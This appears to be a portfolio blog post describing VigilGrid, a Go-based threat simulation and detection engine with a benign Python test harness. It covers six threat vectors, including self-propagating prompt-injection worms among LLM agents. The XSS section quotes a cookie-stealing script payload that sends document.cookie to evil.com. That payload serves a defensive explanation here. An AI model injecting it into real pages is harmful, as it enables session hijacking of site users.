# Building VigilGrid: An Open-Source Threat Simulation & Detection Engine for Modern Attack Vectors (DDoS, RATs, and AI Worms)

**Engineered by Omar Tarek Azzam** | Security Engineering & Malware Research

## Introduction

As cyber threats evolve beyond traditional malware into distributed denial-of-service floods, sophisticated Command & Control (C2) RAT infrastructures, and emerging AI agent worms, security teams need robust testing environments. Defensive security tools are often reactive; to truly fortify modern applications, we need proactive, programmable threat simulation engines.

In this project, I present **VigilGrid**—a high-performance threat simulation and detection backend built in **Go**, paired with automated **Python** PoC harnesses to evaluate server resilience against 6 advanced threat vectors.

---

## Architecture Overview

VigilGrid is engineered around a modular, concurrent architecture separating core concerns:

* **High-Concurrency Server (`internal/server`):** Built on Go’s standard `net/http` multiplexer with non-blocking concurrency designed to absorb high-throughput traffic (achieving 2,237+ req/sec throughput).
* **Simulation Engine (`internal/simulation`):** Programmatically generates realistic threat telemetry, metadata, and severity scores.
* **Detection & Security Manager (`internal/detection`, `internal/security`):** Analyzes inbound payloads, flags malicious signatures, and logs quarantined security incidents with thread-safe mutex locking.

---

## Simulating the 6 Core Threat Vectors

VigilGrid models and tests the following attack surfaces:

### 1. Volumetric DDoS Floods (`ddos_flood`)
* **Mechanism:** Simulates 15,000+ Layer-7 GET requests per second.
* **Engineering Challenge:** Maintaining low latency and high concurrency under heavy load. Using Go’s goroutines, my concurrent test harness achieved over 2,237 requests/sec with zero packet loss in local testing.

### 2. Cross-Site Scripting (XSS) (`xss_injection`)
* **Mechanism:** Injects malicious DOM payloads (e.g., `<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>`).
* **Engineering Challenge:** Detecting input reflection and unescaped output rendering before it reaches client browsers.

### 3. Trojan Network Tunnels (`trojan_network`)
* **Mechanism:** Flags suspicious outbound TCP tunneling on non-standard ports (e.g., port `4444`).
* **Engineering Challenge:** Behavioral anomaly detection on unusual socket connection attempts.

### 4. Remote Access Trojans / C2 (`rat_access`)
* **Mechanism:** Simulates hidden WebSocket beaconing and command-polling intervals (e.g., 5-second beacon intervals).
* **Engineering Challenge:** Tracking persistent client sessions and identifying covert communication channels.

### 5. AI Agent Worms (`ai_worm`)
* **Mechanism:** The frontier of autonomous threats. Simulates self-replicating recursive prompt injection propagating across decentralized LLM agent nodes.
* **Engineering Challenge:** Monitoring propagation velocity and quarantined node count in distributed multi-agent systems.

### 6. Unauthorized Camera Access (`unauthorized_camera`)
* **Mechanism:** Attempts background device media capture without explicit user consent.
* **Engineering Challenge:** Strict runtime access control gating and permission auditing.

---

## The Python PoC Automation Harness

To demonstrate this architecture to engineering teams or stakeholders without needing a heavy frontend UI, I developed `demo_simulation.py`—a lightweight Python PoC script that executes all threat vectors against the Go backend in real time:

```python
#!/usr/bin/env python3
import json
import urllib.request

SERVER_URL = "http://localhost:8080/api/v1/simulation/events"

def run_simulation(threat_type, client_id):
    payload = json.dumps({"simulation_type": threat_type, "client_id": client_id}).encode()
    req = urllib.request.Request(SERVER_URL, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as resp:
        return json.loads(resp.read().decode())
```

When executed, the script provides an executive summary table displaying threat severity, detection status, and response latency.

---

## Conclusion & Next Steps

Building VigilGrid bridges the gap between offensive malware research and defensive systems engineering. By combining Go’s backend performance with automated Python PoC test suites, security researchers can continuously validate security posture against tomorrow's threats.

* **Portfolio & Technical Case Study:** [omar-azzam-sec.github.io/povb](https://omar-azzam-sec.github.io/povb/)

---

## Contact & Research Inquiries

For security research collaboration, contract engineering, or technical discussions, reach out directly:

* **Name:** Omar Tarek Azzam
* **Email:** omar.t.azzam@gmail.com
* **Phone / WhatsApp:** +20 114 722 5443
